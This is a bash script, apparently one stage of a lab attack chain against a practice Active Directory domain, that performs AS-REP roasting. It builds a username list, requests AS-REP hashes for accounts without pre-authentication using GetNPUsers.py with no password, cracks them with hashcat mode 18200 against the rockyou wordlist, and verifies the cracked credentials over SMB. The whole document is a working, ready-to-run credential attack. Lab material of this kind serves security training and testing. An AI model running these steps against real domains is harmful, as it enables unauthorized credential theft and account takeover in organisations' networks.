#!/usr/bin/env bash
# ============================================================================
# Stage 3: AS-REP Roasting - target svc_web
# This path requires NO valid credentials at all if you already know a
# candidate username list - but we use jdoe's creds here just to also pull
# the full user list first in one pass for realism.
# ============================================================================
set -euo pipefail

DC_IP="10.10.10.10"
DOMAIN="goadlite.local"

echo "[*] Building a username list (reuse ldap_dump output from stage 1, or list manually)..."
cat > users.txt <<EOF
jdoe
asmith
helpdesk01
svc_sql
svc_web
svc_backup
EOF

echo "[*] Requesting AS-REP for accounts with pre-auth disabled (no password needed yet)..."
GetNPUsers.py "${DOMAIN}/" -usersfile users.txt -no-pass -dc-ip "$DC_IP" -outputfile asrep_hashes.txt

echo "[*] Cracking AS-REP hash with Hashcat (mode 18200)..."
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force
hashcat -m 18200 asrep_hashes.txt --show

# Expected: svc_web's AS-REP hash cracks because its password is also set to
# the lab-weak default/pattern. Verify access:
#   nxc smb 10.10.10.10 -u svc_web -p '<cracked password>'
